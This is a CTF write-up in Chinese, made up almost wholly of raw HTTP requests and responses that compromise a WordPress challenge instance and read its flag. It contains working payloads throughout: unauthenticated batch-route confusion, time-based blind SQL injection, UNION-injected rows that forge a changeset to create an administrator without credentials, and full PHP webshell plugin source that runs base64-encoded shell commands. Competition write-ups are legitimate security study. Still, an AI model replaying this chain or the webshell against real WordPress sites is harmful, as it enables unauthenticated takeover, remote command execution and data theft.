### 0-1 指纹：首页

```http
GET / HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:52 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!doctype html>
<html lang="zh-CN">
<head>
<meta charset="UTF-8">
<title>前端入门手记 &#8211; 一个简单搭建的网站</title>
...
<meta name="generator" content="WordPress 6.9.4" />
...
<form class="header-search" role="search" method="get" action="http://110.42.47.164:32018/">
    <input id="header-blog-search" type="search" name="s" ...>
</form>
...
<a class="post-row" href="http://110.42.47.164:32018/css-basics/">...</a>
<a class="post-row" href="http://110.42.47.164:32018/html-tags/">...</a>
```

### 0-2 指纹：REST 路由表

```http
GET /wp-json/ HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Date: Thu, 19 Nov 2026 05:17:53 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"namespace":"","routes":{"/":{"namespace":"","methods":["GET"],"endpoints":[...]},
"/batch/v1":{"namespace":"","methods":["POST"],"endpoints":[{"methods":["POST"],
"args":{"validation":{"type":"string","enum":["require-all-validate","normal"],"default":"normal"},
"requests":{"type":"array","maxItems":25,"items":{"type":"object","properties":{
"method":{"type":"string","enum":["POST","PUT","PATCH","DELETE"]},
"path":{"type":"string"},"body":{"type":"object"},"headers":{"type":"object"}}}}}}]},
 ... 共 127 条路由，命名空间只有 oembed/1.0、wp/v2、wp-site-health/v1、wp-block-editor/v1、wp-abilities/v1，
 没有任何自定义插件路由 ...}
```

### 0-3 指纹：用户枚举

```http
GET /wp-json/wp/v2/users HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-WP-Total: 1
X-WP-TotalPages: 1
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

[{"id":1,"name":"admin","url":"http://localhost:8080","description":"","link":"http://110.42.47.164:32018/author/admin/","slug":"admin","avatar_urls":{...}}]
```

### 1 无认证 batch 路由混淆探测

`responses[1]` 里嵌套的 `responses[1]` 是**真实的 /wp/v2/posts 结果**——未认证就能穿到内层派发。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 305

{"requests": [{"method": "POST", "path": "///"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/posts"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Date: Thu, 19 Nov 2026 05:17:59 GMT
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Link: <http://110.42.47.164:32018/wp-json/>; rel="https://api.w.org/"
X-Content-Type-Options: nosniff
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[
 {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
 {"body":{"responses":[
   {"body":{"code":"parse_path_failed","message":"Could not parse the path.","data":{"status":400}},"status":400,"headers":[]},
   {"body":[{"id":5,"slug":"css-basics","status":"publish","type":"post",
             "title":{"rendered":"CSS 入门：从选择器到页面布局"},
             "guid":{"rendered":"http://localhost:8080/css-basics"},"author":1, ...},
            {"id":4,"slug":"html-tags", ... ,"author":1, ...}],
    "status":200,"headers":{"X-WP-Total":"2","X-WP-TotalPages":"1"}},
   {"body":{"code":"rest_invalid_handler","message":"The handler for the route is invalid","data":{"status":500}},"status":500,"headers":[]}]},
  "status":207,"headers":[]},
 {"body":{"code":"rest_batch_not_allowed","message":"The requested route does not support batch requests.","data":{"status":400}},"status":400,"headers":[]}]}
```

### 2-1 盲注基线：SLEEP(0)

内层 `GET /wp/v2/users?author_exclude=0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -`。路由混淆使 `/wp/v2/users` 的 `author_exclude` 被交给 posts 的 `WP_Query`，拼成 `post_author NOT IN (0) OR (SELECT 1 FROM (SELECT SLEEP(0))x)-- -)`。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 485

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20SLEEP%280%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 2-2 盲注基线：SLEEP(4)

实测耗时 0.30s ↔ 4.32s，两个基线差 4s → 时间盲注成立。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 485

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20SLEEP%284%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 2-3 布尔 oracle：取表前缀

把 `IF(cond,SLEEP(0.6),0)` 当比较器，二分出长度/字符。表前缀读出 `wp_`。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 774

{"requests": [{"method": "POST", "path": "/v2/categories", "body": {"name": "x"}}, {"method": "POST", "path": "///", "body": {"name": "x"}}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "POST", "path": "///"}, {"method": "GET", "path": "/wp/v2/users?author_exclude=0%29%20OR%20%28SELECT%201%20FROM%20%28SELECT%20IF%28%28CHAR_LENGTH%28COALESCE%28%28SELECT%20TABLE_NAME%20FROM%20INFORMATION_SCHEMA.TABLES%20WHERE%20TABLE_SCHEMA%3DDATABASE%28%29%20AND%20RIGHT%28TABLE_NAME%2C6%29%3D0x5f706f737473%20ORDER%20BY%20CHAR_LENGTH%28TABLE_NAME%29%2CTABLE_NAME%20LIMIT%201%29%2C%27%27%29%29%3E%3D6%29%2CSLEEP%280.6%29%2C0%29%29x%29--%20-"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1", "body": {"requests": []}}]}
```

### 3 只读注入 → 真实写库：种 3 个 oEmbed cache

`/wp/v2/widgets` 这个 create 路由把 `per_page=-1&orderby=none` 透传给 `WP_Query`，`UNION ALL SELECT` 的伪行先被解析成 post，再由 `[embed]` 短代码触发 `wp_oembed_get()`，把 `oembed_cache` 真实写进数据库——**读注入被升级成写原语**。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 1282

{"requests": [{"method": "POST", "path": "http://:"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "GET", "path": "http://:"}, {"method": "GET", "path": "/wp/v2/widgets?author_exclude=1%29+AND+1%3D0+UNION+ALL+SELECT+0%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636305b2f656d6265645d5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636315b2f656d6265645d5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636325b2f656d6265645d%2C0x73656564%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x73656564%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+--+-&per_page=-1&orderby=none&context=view"}, {"method": "GET", "path": "/wp/v2/posts"}]}}, {"method": "POST", "path": "/batch/v1"}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...{"body":{"responses":[...,{"body":[{...},{"id":9,"post_type":"oembed_cache"},...],"status":200},...]}...]}
```

### 4 伪造 changeset 提权 + 重入 parse_request，无凭据创建管理员

7 条伪行的父子关系构成一个环：`trigger`(publish) → `changeset`(post_status=future, post_type=customize_changeset, 内容是带 `user_id=1` 的 nav_menu_item 变更集) → `cache` → `nav`(nav_menu_item) → `parse`(post_type=request) → `inner` → 回到 `trigger`。内层的 `POST /wp/v2/users` 被派发两次，**每次都命中已被提权的请求上下文**，于是管理员创建成功。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 4425

{"requests": [{"method": "POST", "path": "http://:"}, {"method": "POST", "path": "/wp/v2/posts", "body": {"requests": [{"method": "GET", "path": "http://:"}, {"method": "GET", "path": "/wp/v2/widgets?author_exclude=1%29+AND+1%3D0+UNION+ALL+SELECT+0%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x5b656d6265642077696474683d2235303022206865696768743d22373530225d687474703a2f2f3131302e34322e34372e3136343a33323031382f6373732d6261736963732f3f613162326333643465356636315b2f656d6265645d%2C0x74726967676572%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x74726967676572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+9%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x7b226e61765f6d656e755f6974656d5b313830303030303034335d223a7b2276616c7565223a7b226f626a6563745f6964223a302c226f626a656374223a22222c226d656e755f6974656d5f706172656e74223a302c22706f736974696f6e223a302c2274797065223a22637573746f6d222c227469746c65223a2270726f6f66222c2275726c223a2268747470733a2f2f6769746875622e636f6d2f64696e6f736e2f7770327368656c6c2d6c6162222c22746172676574223a22222c22617474725f7469746c65223a22222c226465736372697074696f6e223a2270726f6f66222c22636c6173736573223a22222c2278666e223a22222c22737461747573223a227075626c697368222c226e61765f6d656e755f7465726d5f6964223a302c225f696e76616c6964223a66616c73657d2c2274797065223a226e61765f6d656e755f6974656d222c22757365725f6964223a317d7d%2C0x6368616e6765736574%2C%27%27%2C0x667574757265%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x35663263386131652d396433622d346337652d386132312d376236643465306631633933%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C1800000042%2C%27%27%2C0%2C0x637573746f6d697a655f6368616e6765736574%2C%27%27%2C0+UNION+ALL+SELECT+1800000042%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x6f75746572%2C0x6f75746572%2C%27%27%2C0x6472616674%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6f75746572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C9%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+10%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C0x6361636865%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6361636865%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C9%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+UNION+ALL+SELECT+1800000043%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x6e6176%2C0x6e6176%2C%27%27%2C0x7075626c697368%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x6e6176%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C11%2C%27%27%2C0%2C0x6e61765f6d656e755f6974656d%2C%27%27%2C0+UNION+ALL+SELECT+11%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x7061727365%2C0x7061727365%2C%27%27%2C0x7061727365%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x7061727365%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C1800000044%2C%27%27%2C0%2C0x72657175657374%2C%27%27%2C0+UNION+ALL+SELECT+1800000044%2C1%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C0x696e6e6572%2C0x696e6e6572%2C%27%27%2C0x6472616674%2C0x636c6f736564%2C0x636c6f736564%2C%27%27%2C0x696e6e6572%2C%27%27%2C%27%27%2C0x323032302d30312d30312030303a30303a3030%2C0x323032302d30312d30312030303a30303a3030%2C%27%27%2C11%2C%27%27%2C0%2C0x706f7374%2C%27%27%2C0+--+-&per_page=-1&orderby=none&context=view"}, {"method": "GET", "path": "/wp/v2/posts"}, {"method": "POST", "path": "/wp/v2/users", "body": {"username": "w2s_a1b2c3d4e5f6", "email": "w2s_a1b2c3d4e5f6@wp2shell.local", "password": "W2s!Kq7nZ2pXvR4tLm9WbYc", "roles": ["administrator"]}}, {"method": "POST", "path": "/wp/v2/users", "body": {"username": "w2s_a1b2c3d4e5f6", "email": "w2s_a1b2c3d4e5f6@wp2shell.local", "password": "W2s!Kq7nZ2pXvR4tLm9WbYc", "roles": ["administrator"]}}]}}, {"method": "POST", "path": "/batch/v1"}]}
```

响应：

```http
HTTP/1.1 207 Multi-Status
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Allow: POST
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"responses":[...]}
```

**被写进 changeset 的那段内容**（hex 编码前的明文）：

```json
{"nav_menu_item[1800000043]":{"value":{"object_id":0,"object":"","menu_item_parent":0,"position":0,"type":"custom","title":"proof","url":"https://github.com/dinosn/wp2shell-lab","target":"","attr_title":"","description":"proof","classes":"","xfn":"","status":"publish","nav_menu_term_id":0,"_invalid":false},"type":"nav_menu_item","user_id":1}}
```

### 5-1 取 test cookie

```http
GET /wp-login.php HTTP/1.1
Host: 110.42.47.164:32018
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

<!DOCTYPE html>
<html lang="zh-CN">
...
<input type="hidden" name="redirect_to" value="http://110.42.47.164:32018/wp-admin/" />
<input type="hidden" name="testcookie" value="1" />
```

### 5-2 用伪造的管理员登录

```http
POST /wp-login.php HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/x-www-form-urlencoded
Cookie: wordpress_test_cookie=WP%20Cookie%20check
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 141

log=w2s_a1b2c3d4e5f6&pwd=W2s%21Kq7nZ2pXvR4tLm9WbYc&wp-submit=Log+In&redirect_to=http%3A%2F%2F110.42.47.164%3A32018%2Fwp-admin%2F&testcookie=1
```

响应：

```http
HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Set-Cookie: wordpress_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/wp-admin; HttpOnly
Set-Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>; path=/; HttpOnly
Location: http://110.42.47.164:32018/wp-admin/
Connection: close
Content-Type: text/html; charset=UTF-8
```

### 5-3 验证已登录（能在用户列表里看到自己）

```http
GET /wp-admin/users.php HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<tr id="user-1"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=1">admin</a></strong><br />
  <div class="row-actions">... 管理员 ...</div>
</td></tr>
<tr id="user-<id>"><td class="username column-username has-row-actions">
  <strong><a href="user-edit.php?user_id=<id>">w2s_a1b2c3d4e5f6</a></strong><br />
</td></tr>
...
```

### 6-1 取插件上传 nonce

```http
GET /wp-admin/plugin-install.php?tab=upload HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<form method="post" enctype="multipart/form-data" class="wp-upload-form"
      action="http://110.42.47.164:32018/wp-admin/update.php?action=upload-plugin">
  <input type="hidden" id="_wpnonce" name="_wpnonce" value="<nonce>" />
  <input type="hidden" name="_wp_http_referer" value="/wp-admin/plugin-install.php?tab=upload" />
  <label class="screen-reader-text" for="pluginzip">...</label>
  <input type="file" name="pluginzip" id="pluginzip" />
  <input type="submit" name="install-plugin-submit" class="button" value="现在安装" />
</form>
```

### 6-2 上传 webshell 插件

`wp2shell-0f1e2d3c4b5a.zip` 内只有 `wp2shell-0f1e2d3c4b5a/wp2shell-0f1e2d3c4b5a.php`（898 字节，zip 共 646 字节）：

```php
<?php
/* Plugin Name: wp2shell-0f1e2d3c4b5a */
add_action('rest_api_init', function () {
    register_rest_route('wp2shell/v1', '/9a8b7c6d5e4f3a2b1c0d9e8f', array(
        'methods' => 'POST', 'permission_callback' => '__return_true',
        'callback' => function ($r) {
            if ($r->get_param('rm')) {
                require_once ABSPATH.'wp-admin/includes/plugin.php';
                deactivate_plugins(plugin_basename(__FILE__), true);
                @unlink(__FILE__);
                return new WP_REST_Response(array(
                    'marker' => '112233445566778899aabbcc', 'output' => 'WP2SHELL_REMOVED'));
            }
            ob_start(); passthru(base64_decode($r->get_param('c')).' 2>&1');
            $o = ob_get_clean();
            return new WP_REST_Response(array(
                'marker' => '112233445566778899aabbcc', 'output' => $o));
        },
    ));
});

```

multipart 报文（第二段是 zip 的原始字节，这里用 `<646 bytes of wp2shell-0f1e2d3c4b5a.zip>` 占位，其余逐字节照发）：

```http
POST /wp-admin/update.php?action=upload-plugin HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
Content-Type: multipart/form-data; boundary=----wp2shell5f3a9c1e7b2d4086
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Content-Length: 1062
Connection: close

------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="_wpnonce"

3f9c1d7e2a
------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="_wp_http_referer"

/wp-admin/plugin-install.php?tab=upload
------wp2shell5f3a9c1e7b2d4086
Content-Disposition: form-data; name="pluginzip"; filename="wp2shell-0f1e2d3c4b5a.zip"
Content-Type: application/zip

<646 bytes of wp2shell-0f1e2d3c4b5a.zip>
------wp2shell5f3a9c1e7b2d4086--
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: text/html; charset=UTF-8

...
<div class="updated"><p>插件安装成功。</p>
<p><a href="http://110.42.47.164:32018/wp-admin/plugins.php?action=activate&amp;plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&amp;_wpnonce=<nonce>" target="_parent">启用插件</a></p></div>
```

### 6-3 激活插件

```http
GET /wp-admin/plugins.php?action=activate&plugin=wp2shell-0f1e2d3c4b5a%2Fwp2shell-0f1e2d3c4b5a.php&_wpnonce=<nonce> HTTP/1.1
Host: 110.42.47.164:32018
Cookie: wordpress_logged_in_<hash>=w2s_a1b2c3d4e5f6%7C1795xxxxxx%7C<hash>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close


```

响应：

```http
HTTP/1.1 302 Found
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Location: http://110.42.47.164:32018/wp-admin/plugins.php?activate=true&plugin_status=all
Connection: close
Content-Type: text/html; charset=UTF-8
```

### 7-1 执行 `id`

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 13

{"c": "aWQ="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
X-Robots-Tag: noindex
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc",
 "output":"uid=10001(wpuser) gid=10001(wpuser) groups=10001(wpuser)\n"}
```

### 7-2 列出根目录，发现 `/flag -> /tmp/flag`

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 57

{"c": "bHMgLWxhIC8gJiYgZWNobyAtLS0gJiYgbHMgLWxhIC90bXA="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"total 64\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 .\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 ..\n
-rwxr-xr-x    1 root     root             0 Nov 19 04:26 .dockerenv\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 bin\n
drwxr-xr-x    5 root     root           340 Nov 19 04:26 dev\n
drwxr-xr-x    1 root     root          4096 Nov 19 04:26 etc\n
lrwxrwxrwx    1 root     root            10 Nov 19 04:26 flag -> /tmp/flag\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 home\n
...\n
-rwxr-xr-x    1 root     root           672 Nov 19 04:26 start.sh\n
...\n
---\n
total 48\n
-rw-r--r--    1 root     root             0 Nov 19 04:26 .ctf-seeded\n
drwxr-xr-x    3 apache   apache        4096 Nov 19 04:26 apache\n
-r--------    1 wpuser   wpuser          39 Nov 19 04:26 flag\n
-rw-r--r--    1 root     root             2 Nov 19 04:26 httpd.pid\n
drwxr-xr-x    1 mysql    mysql         4096 Nov 19 04:26 mysql\n
drwxr-xr-x    2 root     root          4096 Nov 19 04:26 run\n
drwxr-xr-x    1 apache   apache        4096 Nov 19 04:26 wp-content\n
-rw-r--r--    1 root     root            55 Nov 19 04:26 wp-load.php\n"}
```

### 7-3 读 flag（最终一击）

`c` = base64(`cat /flag`) = `Y2F0IC9mbGFn`。

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 21

{"c": "Y2F0IC9mbGFn"}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":"ISCTF{5e585de198f6ce4de76927c45df5056b}\n"}
```

### 7-4 读 /start.sh 还原部署逻辑

8 个 salt 都是启动时 `od -An -N32 -tx1 /dev/urandom` 现生成的 → 数据库里查不到、离线伪造登录 cookie 这条路是死的，只能真拿 RCE。

```http
POST /?rest_route=/wp2shell/v1/9a8b7c6d5e4f3a2b1c0d9e8f HTTP/1.1
Host: 110.42.47.164:32018
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36
Connection: close
Content-Length: 29

{"c": "Y2F0IC9zdGFydC5zaA=="}
```

响应：

```http
HTTP/1.1 200 OK
Server: Apache/2.4.65 (Unix)
X-Powered-By: PHP/8.3.36
Connection: close
Transfer-Encoding: chunked
Content-Type: application/json; charset=UTF-8

{"marker":"112233445566778899aabbcc","output":
"#!/bin/sh\n
echo $FLAG > /flag\n
export FLAG=flag{no_flag}\n
FLAG=flag{no_flag}\n
chown apache:apache /flag\n
chown -R apache:apache /var/www/localhost/htdocs\n
mariadb-install-db --user=mysql --group=mysql --datadir=/var/lib/mysql\n
mkdir /run/mysqld\n
chown mysql:mysql /run/mysqld\n
sed -i s/skip-networking//g /etc/my.cnf.d/mariadb-server.cnf\n
mariadbd-safe --nowatch\n
sleep 5\n
mariadb < /tmp/seed/db.sql\n
for key in AUTH_KEY SECURE_AUTH_KEY LOGGED_IN_KEY NONCE_KEY AUTH_SALT SECURE_AUTH_SALT LOGGED_IN_SALT NONCE_SALT; do\n
    salt=\"$(od -An -N32 -tx1 /dev/urandom | tr -d '[:space:]')\"\n
